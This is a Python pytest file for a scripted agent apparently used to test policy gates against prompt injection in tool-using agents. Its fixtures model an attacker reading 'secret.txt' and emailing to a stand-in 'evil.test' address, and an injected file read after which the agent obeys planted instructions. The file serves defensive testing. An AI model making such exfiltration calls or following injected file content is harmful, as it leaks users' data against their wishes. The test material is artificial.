"""Mode W scripted agent (ARCHITECTURE §8.5; D-52 amendment)."""

from __future__ import annotations

import pytest

from agents.scripted import ScriptedAgent

READ_TOOLS = frozenset({"read_file", "list_files"})
LIST = {"tool": "list_files", "args": {}}
READ_A = {"tool": "read_file", "args": {"file_id": "a.txt"}}
READ_B = {"tool": "read_file", "args": {"file_id": "b.txt"}}
SEND = {"tool": "send_email", "args": {"to": ["dana@corp.test"]}}
ATTACK = {"tool": "send_email", "args": {"to": ["x@evil.test"]}}
ATTACK_READ = {"tool": "read_file", "args": {"file_id": "secret.txt"}}
BLOCKED = {"status": "blocked", "message": "This action was blocked by policy."}


class FakeTools:
    """Records calls. `blocked` lists the call indexes (from 0) that the gate blocks."""

    def __init__(self, blocked=(), abort_at=None):
        self.calls = []
        self.turns = []
        self.blocked = set(blocked)
        self.abort_at = abort_at

    def begin_turn(self, turn):
        self.turns.append(turn)

    def call(self, tool, args):
        index = len(self.calls)
        if index == self.abort_at:
            raise RuntimeError("stop")
        self.calls.append({"tool": tool, "args": args})
        if index in self.blocked:
            return dict(BLOCKED)
        return {"status": "ok", "content": f"result {index}"}


def _agent(reference, attacker=(), trigger=None) -> ScriptedAgent:
    return ScriptedAgent(reference, attacker, trigger, read_tools=READ_TOOLS)


def _run(agent, tools=None) -> tuple[str, FakeTools]:
    tools = tools or FakeTools()
    return agent.run(tools, tools.begin_turn), tools


def test_benign_runs_the_reference_in_order():
    _, tools = _run(_agent([LIST, READ_A, SEND]))
    assert tools.calls == [LIST, READ_A, SEND]


@pytest.mark.parametrize(
    ("trigger", "expected"),
    [
        (0, [LIST, ATTACK, READ_A, READ_B]),
        (1, [LIST, READ_A, ATTACK, READ_B]),
        (2, [LIST, READ_A, READ_B, ATTACK]),
    ],
)
def test_attacker_calls_follow_the_trigger_step_then_the_reference_resumes(trigger, expected):
    _, tools = _run(_agent([LIST, READ_A, READ_B], [ATTACK], trigger))
    assert tools.calls == expected


def test_every_attacker_call_is_proposed_in_order():
    _, tools = _run(_agent([LIST, SEND], [ATTACK_READ, ATTACK], 0))
    assert tools.calls == [LIST, ATTACK_READ, ATTACK, SEND]


def test_each_call_gets_its_own_increasing_turn():
    _, tools = _run(_agent([LIST, READ_A], [ATTACK], 0))
    assert tools.turns == [1, 2, 3]


def test_blocked_call_is_not_retried_and_the_trajectory_resumes():
    tools = FakeTools(blocked={1})
    _run(_agent([LIST, READ_A, SEND], [ATTACK], 0), tools)
    assert tools.calls == [LIST, ATTACK, READ_A, SEND]


def test_final_answer_joins_read_results_in_order():
    answer, _ = _run(_agent([LIST, READ_A, SEND]))
    assert answer == "result 0\nresult 1"


def test_final_answer_leaves_out_mutators():
    answer, _ = _run(_agent([SEND, READ_A]))
    assert answer == "result 1"


def test_final_answer_leaves_out_attacker_reads():
    answer, _ = _run(_agent([LIST, READ_A], [ATTACK_READ], 0))
    assert answer == "result 0\nresult 2"
    assert "result 1" not in answer


def test_final_answer_leaves_out_blocked_reads():
    answer, _ = _run(_agent([LIST, READ_A, READ_B]), FakeTools(blocked={1}))
    assert answer == "result 0\nresult 2"


def test_final_answer_is_empty_when_nothing_was_read():
    answer, _ = _run(_agent([SEND]))
    assert answer == ""


def test_agent_exceptions_propagate_and_the_answer_so_far_stays_readable():
    agent = _agent([LIST, READ_A, READ_B])
    with pytest.raises(RuntimeError):
        agent.run(FakeTools(abort_at=1), lambda turn: None)
    assert agent.final_answer == "result 0"


def test_final_answer_before_a_run_is_empty():
    assert _agent([LIST]).final_answer == ""


@pytest.mark.parametrize("trigger", [None, -1, 2, True])
def test_bad_trigger_step_with_attacker_calls_raises(trigger):
    with pytest.raises(ValueError, match="trigger_step"):
        _agent([LIST, READ_A], [ATTACK], trigger)


# --- Injected read (D-63; ARCHITECTURE §8.5 item 2) -----------------------------------------------

INJECTED = {"tool": "read_file", "args": {"file_id": "planted.txt"}}


def _injected(reference, attacker, trigger, injection_read=INJECTED) -> ScriptedAgent:
    return ScriptedAgent(
        reference, attacker, trigger, read_tools=READ_TOOLS, injection_read=injection_read
    )


def test_injected_read_follows_the_trigger_step_and_precedes_the_attacker_calls():
    _, tools = _run(_injected([LIST, READ_A, SEND], [ATTACK_READ, ATTACK], 0))
    assert tools.calls == [LIST, INJECTED, ATTACK_READ, ATTACK, READ_A, SEND]


def test_injected_read_takes_its_own_turn():
    _, tools = _run(_injected([LIST, SEND], [ATTACK], 0))
    assert tools.turns == [1, 2, 3, 4]


def test_injected_read_is_left_out_of_the_final_answer():
    answer, _ = _run(_injected([LIST, READ_A], [ATTACK], 0))
    assert answer == "result 0\nresult 3"


def test_attacker_calls_follow_a_stopped_injected_read():
    # D-63 item 3: worst case, the agent obeys the injection even if the read was stopped.
    tools = FakeTools(blocked={1})
    _run(_injected([LIST, SEND], [ATTACK], 0), tools)
    assert tools.calls == [LIST, INJECTED, ATTACK, SEND]


def test_no_injected_read_is_the_old_plan():
    _, tools = _run(_injected([LIST, SEND], [ATTACK], 0, injection_read=None))
    assert tools.calls == [LIST, ATTACK, SEND]


def test_injected_read_without_attacker_calls_raises():
    with pytest.raises(ValueError, match="injection_read"):
        _injected([LIST, SEND], [], None)


@pytest.mark.parametrize(
    "bad",
    [SEND, {"tool": "read_file"}, {"tool": "read_file", "args": "planted.txt"}, "read_file"],
)
def test_injected_read_must_be_a_read_call(bad):
    with pytest.raises(ValueError, match="injection_read"):
        _injected([LIST, SEND], [ATTACK], 0, injection_read=bad)
